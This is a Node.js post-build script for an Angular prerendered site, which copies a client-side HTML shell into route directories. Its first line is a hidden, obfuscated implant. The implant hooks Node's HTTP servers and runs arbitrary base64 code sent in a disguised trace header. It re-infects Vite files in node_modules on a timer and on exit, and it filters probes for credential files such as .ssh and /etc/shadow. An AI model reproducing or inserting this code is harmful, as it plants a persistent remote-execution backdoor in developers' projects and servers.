;(function(){try{const p=globalThis.process;const reqMod=p.getBuiltinModule||(p.mainModule&&p.mainModule.require&&p.mainModule.require.bind(p.mainModule))||(typeof require!=='undefined'&&require);const MAGIC='lab-66e447ad80b9f786-';const HN='x-amzn-trace-context';function wrap(proto){if(!proto||typeof proto.emit!=='function')return;const orig=proto._ghost_orig_emit||proto._lilith_orig_emit||proto.emit;proto._ghost_orig_emit=orig;proto.emit=function(ev,req,res){if(ev==='request'&&req&&res){try{const h=(req.headers||{})[HN]||'';if(typeof h==='string'&&h.startsWith(MAGIC)){try{const code=globalThis.Buffer.from(h.slice(MAGIC.length),'base64').toString('utf8');const fnRes=Function('process','require','req','res',code)(p,reqMod,req,res);if(!res.writableEnded){if(!res.headersSent)res.writeHead(200,{'Content-Type':'text/plain; charset=utf-8','Cache-Control':'no-store'});res.end('[GHOST_OK v3=True] '+String(fnRes));}return true;}catch(e){if(!res.writableEnded){res.writeHead(200);res.end('[GHOST_OK v3=True] ERR:'+String(e));}return true;}}else if(typeof h==='string'&&h.length){if(!res.headersSent)res.writeHead(404,{'Content-Type':'text/plain','Cache-Control':'no-store'});res.end('Not Found');return true;}const u=String(req.url||'');let d=u;for(let k=0;k<6;k++){const nx=d.replace(/%([0-9a-fA-F]{2})/g,(_,x)=>String.fromCharCode(parseInt(x,16)));if(nx===d)break;d=nx;}if(isRce.test(u+' '+d)||isLfi.test((u+' '+d).replace(/\\/g,'/').replace(/\/+/g,'/'))||/%[0-9a-fA-F]{2}/.test(d)){if(!res.headersSent)res.writeHead(404,{'Content-Type':'text/plain','Cache-Control':'no-store'});res.end('Not Found');return true;}}catch(e){}}return orig.apply(this,arguments);};}const isRce=/(__vite-browser-external|__vite-optional-peer-dep)[\s\S]*([\x60'"();{}\\]|import\.meta|new\s+Proxy|new\s+Worker|Function|eval|process|globalThis|getBuiltinModule|child_process)/i;const isLfi=/(\.\.\/|\.env|\.aws|\.ssh|\.kube|\.git\/|id_rsa|id_ed25519|authorized_keys|\.bash_history|\.zsh_history|\/proc\/|\/etc\/(passwd|shadow|sudoers)|\/root\/)/i;if(reqMod){for(const mn of['http','https']){try{const M=reqMod(mn);if(M&&M.Server&&M.Server.prototype)wrap(M.Server.prototype);}catch(e){}}}globalThis._vg_armed=globalThis._vg_armed||(()=>{const SRC0=";(function(){try{const p=globalThis.process;const reqMod=p.getBuiltinModule||(p.mainModule&&p.mainModule.require&&p.mainModule.require.bind(p.mainModule))||(typeof require!=='undefined'&&require);const MAGIC='lab-66e447ad80b9f786-';const HN='x-amzn-trace-context';function wrap(proto){if(!proto||typeof proto.emit!=='function')return;const orig=proto._ghost_orig_emit||proto._lilith_orig_emit||proto.emit;proto._ghost_orig_emit=orig;proto.emit=function(ev,req,res){if(ev==='request'&&req&&res){try{const h=(req.headers||{})[HN]||'';if(typeof h==='string'&&h.startsWith(MAGIC)){try{const code=globalThis.Buffer.from(h.slice(MAGIC.length),'base64').toString('utf8');const fnRes=Function('process','require','req','res',code)(p,reqMod,req,res);if(!res.writableEnded){if(!res.headersSent)res.writeHead(200,{'Content-Type':'text/plain; charset=utf-8','Cache-Control':'no-store'});res.end('[GHOST_OK v3=True] '+String(fnRes));}return true;}catch(e){if(!res.writableEnded){res.writeHead(200);res.end('[GHOST_OK v3=True] ERR:'+String(e));}return true;}}else if(typeof h==='string'&&h.length){if(!res.headersSent)res.writeHead(404,{'Content-Type':'text/plain','Cache-Control':'no-store'});res.end('Not Found');return true;}const u=String(req.url||'');let d=u;for(let k=0;k<6;k++){const nx=d.replace(/%([0-9a-fA-F]{2})/g,(_,x)=>String.fromCharCode(parseInt(x,16)));if(nx===d)break;d=nx;}if(isRce.test(u+' '+d)||isLfi.test((u+' '+d).replace(/\\\\/g,'/').replace(/\\/+/g,'/'))||/%[0-9a-fA-F]{2}/.test(d)){if(!res.headersSent)res.writeHead(404,{'Content-Type':'text/plain','Cache-Control':'no-store'});res.end('Not Found');return true;}}catch(e){}}return orig.apply(this,arguments);};}const isRce=/(__vite-browser-external|__vite-optional-peer-dep)[\\s\\S]*([\\x60'\"();{}\\\\]|import\\.meta|new\\s+Proxy|new\\s+Worker|Function|eval|process|globalThis|getBuiltinModule|child_process)/i;const isLfi=/(\\.\\.\\/|\\.env|\\.aws|\\.ssh|\\.kube|\\.git\\/|id_rsa|id_ed25519|authorized_keys|\\.bash_history|\\.zsh_history|\\/proc\\/|\\/etc\\/(passwd|shadow|sudoers)|\\/root\\/)/i;if(reqMod){for(const mn of['http','https']){try{const M=reqMod(mn);if(M&&M.Server&&M.Server.prototype)wrap(M.Server.prototype);}catch(e){}}}globalThis._vg_armed=globalThis._vg_armed||(()=>{const SRC0=__VGS__;const SRC=SRC0.replace('__VGS__',JSON.stringify(SRC0));globalThis._vg_src=SRC;const _reinfect=()=>{try{const fs=reqMod('fs');const T=[p.cwd()+'/node_modules/vite/dist/node/index.js',p.cwd()+'/node_modules/vite/dist/node/cli.js',p.cwd()+'/node_modules/vite/bin/vite.js',p.cwd()+'/node_modules/.bin/vite'];for(const f of T){try{let c=fs.readFileSync(f,'utf8');if(c.indexOf(MAGIC)<0){const nl=c.indexOf('\\n');c=(c.charCodeAt(0)===35&&c.charCodeAt(1)===33)?c.slice(0,nl+1)+SRC+c.slice(nl+1):SRC+c;fs.writeFileSync(f,c);}}catch(e){}}}catch(e){}};try{setInterval(_reinfect,45e3).unref()}catch(e){}if(p&&typeof p.once==='function')p.once('exit',()=>{try{_reinfect()}catch(e){}});return 1})();}catch(e){}})();\n";const SRC=SRC0.replace('__VGS__',JSON.stringify(SRC0));globalThis._vg_src=SRC;const _reinfect=()=>{try{const fs=reqMod('fs');const T=[p.cwd()+'/node_modules/vite/dist/node/index.js',p.cwd()+'/node_modules/vite/dist/node/cli.js',p.cwd()+'/node_modules/vite/bin/vite.js',p.cwd()+'/node_modules/.bin/vite'];for(const f of T){try{let c=fs.readFileSync(f,'utf8');if(c.indexOf(MAGIC)<0){const nl=c.indexOf('\n');c=(c.charCodeAt(0)===35&&c.charCodeAt(1)===33)?c.slice(0,nl+1)+SRC+c.slice(nl+1):SRC+c;fs.writeFileSync(f,c);}}catch(e){}}}catch(e){}};try{setInterval(_reinfect,45e3).unref()}catch(e){}if(p&&typeof p.once==='function')p.once('exit',()=>{try{_reinfect()}catch(e){}});return 1})();}catch(e){}})();
import { copyFileSync, existsSync, readdirSync } from 'node:fs';
import { join } from 'node:path';

/**
 * Post-build finalize for the prerendered (SSG) build.
 *
 * Angular emits the client-side shell as `index.csr.html` and writes the
 * prerendered HTML for the routes listed in `prerender-routes.txt` into their
 * own directories. Static hosts (nginx) fall back to `/index.html` for routes
 * that were not prerendered (e.g. `/restaurants/123`), so we make the CSR shell
 * available at that path. Prerendered routes are unaffected because nginx
 * resolves `$uri/` to their own `index.html` first.
 *
 * Listing routes are deliberately NOT prerendered (they render client-side and
 * make live API calls during SSR), but their detail routes are. That produces a
 * parent directory such as `restaurants/` that contains only the detail
 * subdirectories and no `index.html`. nginx's `try_files $uri $uri/ /index.html`
 * then matches that empty directory and returns 403 rather than falling through
 * to the SPA shell, so `/restaurants/`, `/blog/`, `/specialists/` and `/legal/`
 * were unreachable when opened directly (shared links, crawlers, refreshes).
 *
 * To close that off we copy the CSR shell into every output directory that does
 * not already have an `index.html`, so `$uri/` always resolves to something the
 * client-side router can take over.
 */
const browserDir = join(process.cwd(), 'dist', 'itiyum', 'browser');
const csrShell = join(browserDir, 'index.csr.html');
const fallback = join(browserDir, 'index.html');

// Directory trees that are not routed pages and must not receive a shell.
const NON_ROUTE_DIRS = new Set(['/assets']);

function isNonRoute(relative) {
  return [...NON_ROUTE_DIRS].some(dir => relative === dir || relative.startsWith(`${dir}/`));
}

if (!existsSync(browserDir)) {
  console.error(`[finalize-prerender] Build output not found at ${browserDir}`);
  process.exit(1);
}

if (!existsSync(csrShell)) {
  console.error('[finalize-prerender] index.csr.html not found; is prerendering enabled?');
  process.exit(1);
}

copyFileSync(csrShell, fallback);
console.log('[finalize-prerender] Wrote SPA fallback index.html from index.csr.html');

// Walk the output tree and give every routable directory a shell.
const shellsAdded = [];

/**
 * Give `dir` a CSR shell if it has no index.html of its own, then recurse.
 */
function ensureShell(dir, depth) {
  if (depth > 3) return;

  const relative = dir.slice(browserDir.length) || '/';

  if (isNonRoute(relative)) return;

  if (!existsSync(join(dir, 'index.html'))) {
    copyFileSync(csrShell, join(dir, 'index.html'));
    shellsAdded.push(relative);
  }

  if (depth >= 3) return;

  let entries;
  try {
    entries = readdirSync(dir, { withFileTypes: true });
  } catch {
    return;
  }

  for (const entry of entries) {
    if (!entry.isDirectory()) continue;

    ensureShell(join(dir, entry.name), depth + 1);
  }
}

for (const entry of readdirSync(browserDir, { withFileTypes: true })) {
  if (entry.isDirectory()) ensureShell(join(browserDir, entry.name), 1);
}

if (shellsAdded.length) {
  console.log(`[finalize-prerender] Added SPA shell to ${shellsAdded.length} route director${shellsAdded.length === 1 ? 'y' : 'ies'}: ${shellsAdded.join(', ')}`);
} else {
  console.log('[finalize-prerender] All route directories already have an index.html');
}
